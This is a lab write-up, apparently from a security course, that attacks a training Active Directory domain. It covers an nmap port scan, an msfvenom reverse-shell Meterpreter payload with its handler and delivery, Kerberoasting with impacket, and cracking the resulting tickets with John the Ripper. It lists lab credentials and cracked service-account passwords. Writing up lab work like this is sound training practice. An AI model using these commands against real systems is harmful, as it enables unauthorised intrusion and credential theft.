## Task 1 — Lab Access & Reconnaissance

**MITRE ATT&CK:** [T1046 — Network Service Discovery](https://attack.mitre.org/techniques/T1046/)

### Objective

Confirm lab connectivity from Kali to the domain controller and workstation. Verify that the three core AD ports are reachable and that the Kerberos config file is in place before proceeding with any attacks.

### Environment Map

```
┌─────────────────┐        ┌──────────────────────┐        ┌──────────────────────┐
│   Kali Linux    │        │  WS08-DC             │        │  ws08-win11          │
│  (Attacker)     │◄──────►│  192.168.77.53       │        │  192.168.77.100      │
│  192.168.77.x   │        │  ws08-dc.ws08.local  │◄──────►│  (Windows Client)    │
└─────────────────┘        │  ws08.local          │        └──────────────────────┘
                           └──────────────────────┘
```

### Port Probe — Confirm AD Services Reachable

```bash
# Kerberos (88), LDAP (389), SMB (445)
nmap -p 88,389,445 192.168.77.53
```

**Expected output:**

```
PORT    STATE SERVICE
88/tcp  open  kerberos-sec
389/tcp open  ldap
445/tcp open  microsoft-ds
```

All three open = DC is reachable and AD services are running.

### Get DC Clock Time (required for Kerberos sync later)

```bash
nmap --script smb2-time -p 445 192.168.77.53
```

**Example output:**

```
| smb2-time:
|   date: 2026-12-07T07:01:42Z
```

> Note: DC runs UTC. Save this — you'll need it to manually sync your Kali clock before any Kerberos operation (see Task 5).

### Kerberos Config File

```bash
cat /tmp/krb5.conf
```

**Contents:**

```ini
[libdefaults]
    default_realm = WS08.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
    rdns = false

[realms]
    WS08.LOCAL = {
        kdc = 192.168.77.53
        admin_server = 192.168.77.53
    }

[domain_realm]
    .ws08.local = WS08.LOCAL
    ws08.local = WS08.LOCAL
```

This pins all Kerberos operations to the DC's IP directly, bypassing DNS. Required because DNS lookup for `WS08.LOCAL` fails in this lab environment.

### `/etc/hosts` Entries

```bash
echo "192.168.77.53 ws08-dc.ws08.local ws08-dc" | sudo tee -a /etc/hosts
echo "192.168.77.53 WS08.LOCAL ws08.local" | sudo tee -a /etc/hosts
```

### RDP to Windows Client

```bash
xfreerdp /v:192.168.77.100 /u:student01 /p:'ChamplainWaze!' /sec:rdp
```

> **Lab note:** RDP via NLA/Kerberos breaks when the Kali clock is changed. Use `/sec:rdp` to force classic RDP auth if NLA fails.

### Summary

| Check | Status |
|---|---|
| Port 88 (Kerberos) open | ✅ |
| Port 389 (LDAP) open | ✅ |
| Port 445 (SMB) open | ✅ |
| `/tmp/krb5.conf` exists | ✅ |
| `/etc/hosts` updated | ✅ |
| DC clock time recorded | ✅ |



<img width="909" height="374" alt="image" src="https://github.com/user-attachments/assets/bbdfe6b6-5e5b-4e60-88b0-752616833165" />


<img width="794" height="297" alt="image" src="https://github.com/user-attachments/assets/11e03cb7-3ed1-401b-abe8-c46525387b09" />


<img width="522" height="125" alt="image" src="https://github.com/user-attachments/assets/feccf61b-a941-4f7f-8b97-353f15650635" />


<img width="1278" height="762" alt="image" src="https://github.com/user-attachments/assets/88c29e96-67e9-4156-967f-26dfb360ccd8" />




## Task 3 — Initial Access: Catch the Callback

**MITRE ATT&CK:** [T1566 — Phishing](https://attack.mitre.org/techniques/T1566/) /
[T1059.001 — PowerShell](https://attack.mitre.org/techniques/T1059/001/) /
[T1055 — Process Injection](https://attack.mitre.org/techniques/T1055/)

### Objective

Generate a malicious payload, deliver it to the Windows workstation, catch the
reverse shell callback, and confirm execution context with `sysinfo` and `getuid`.

---

### Step 1 — Generate the Payload (Kali)

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=<YOUR_KALI_IP> \
  LPORT=4444 \
  -f exe \
  -o /tmp/payload.exe
```




### Step 2 — Start the Handler (Kali)

```bash
msfconsole -q
```

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <YOUR_KALI_IP>
set LPORT 4444
set ExitOnSession false
run
```



### Step 3 — Deliver & Execute (ws08-win11)

Transfer the payload to the Windows box (any method):

```bash
# Option A: Python HTTP server on Kali
cd /tmp && python3 -m http.server 8080

# Then on Windows (PowerShell or browser):
# http://<KALI_IP>:8080/payload.exe
```

Run `payload.exe` on the Windows workstation. Defender may need to be
disabled or the payload re-encoded


### Step 4 — Interact with the Session

Once the callback lands in msfconsole:

```
[*] Meterpreter session 1 opened (192.168.77.x:4444 -> 192.168.77.100:XXXXX)

meterpreter > sysinfo
meterpreter > getuid
```



```
meterpreter > sysinfo
Computer        : WS08-WIN11
OS              : Windows 10 (10.0 Build XXXXX)
Architecture    : x64
System Language : en_US
Domain          : WS08
Logged On Users : 2
Meterpreter     : x64/windows

meterpreter > getuid
Server username: WS08\student01
```

---
























## Task 5 — Kerberoasting

**MITRE ATT&CK:** [T1558.003 — Steal or Forge Kerberos Tickets: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/)

### What is Kerberoasting?

Any domain user can request a Kerberos service ticket (TGS) for any Service Principal Name (SPN). The TGS is encrypted with the service account's NTLM hash. By capturing the ticket and cracking it offline, an attacker can recover the plaintext password without ever touching the target service.

### Enumeration

```bash
impacket-GetUserSPNs ws08.local/student01:"$PASS" -dc-ip 192.168.77.53
```

Three service accounts with SPNs were discovered:

| Service Account | SPN |
|---|---|
| `svc_sql` | `MSSQLSvc/ws08-dc.ws08.local:1433` |
| `svc_iis` | `HTTP/ws08-dc.ws08.local` |
| `svc_backup` | `backup/ws08-dc.ws08.local` |
<img width="1254" height="257" alt="image" src="https://github.com/user-attachments/assets/00208b0f-6868-401d-86f9-85807cee8858" />


**Problem: `KRB_AP_ERR_SKEW` (Clock skew too great)**

Kerberos requires clocks to be within 5 minutes of the KDC. The lab DC runs UTC; Kali was in EST (5 hours behind). Additionally, `systemd-timesyncd` kept resetting the clock after manual adjustments.

**Fix:**

```bash
# 1. Disable time sync daemon permanently
sudo systemctl stop systemd-timesyncd
sudo systemctl disable systemd-timesyncd

# 2. Set timezone to UTC (match the DC)
sudo timedatectl set-timezone UTC

# 3. Set clock to match DC time (from nmap smb2-time scan)
sudo date -s "2026-12-07 07:24:00"
```

**Problem: Password with `!` in bash**

`ChamplainWaze!` causes `dquote>` prompt or history expansion errors.

**Fix:** Use a variable:

```bash
PASS='ChamplainWaze!'
impacket-GetUserSPNs ws08.local/student01:"$PASS" -dc-ip 192.168.77.53 -request -outputfile /home/champuser/tgs.txt
```

```bash
sudo apt install impacket-scripts -y


### Ticket Capture

```bash
PASS='ChamplainWaze!'
impacket-GetUserSPNs ws08.local/student01:"$PASS" \
  -dc-ip 192.168.77.53 \
  -request \
  -outputfile /home/champuser/tgs.txt
```

**Output (3 TGS hashes captured):**

```
$krb5tgs$23$*svc_sql$WS08.LOCAL$MSSQLSvc/ws08-dc.ws08.local:1433*$...
$krb5tgs$23$*svc_iis$WS08.LOCAL$HTTP/ws08-dc.ws08.local*$...
$krb5tgs$23$*svc_backup$WS08.LOCAL$backup/ws08-dc.ws08.local*$...
```

Hash format: `$krb5tgs$23$` = Kerberos 5 TGS-REP etype 23 (RC4-HMAC-MD5)

<img width="1244" height="526" alt="image" src="https://github.com/user-attachments/assets/4d626abe-4789-4a79-bb80-f4511ab6571f" />


<img width="1245" height="230" alt="image" src="https://github.com/user-attachments/assets/83c08e64-7b96-4739-9f43-f48125fb989b" />


## Task 6 — Offline Hash Cracking

**MITRE ATT&CK:** [T1110.002 — Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/)

### Wordlist Setup

```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

### Cracking with John the Ripper

```bash
john /home/champuser/tgs.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

<img width="887" height="299" alt="image" src="https://github.com/user-attachments/assets/07473e48-c724-41eb-b847-5ccd5bab6046" />

## Cracked Credentials Summary

| Account | Password | Group Membership |
|---|---|---|
| `svc_sql` | `trustno1!` | — |
| `svc_iis` | `chocolate1!` | — |
| `svc_backup` | `sunshine1!` | **Domain Admins** |



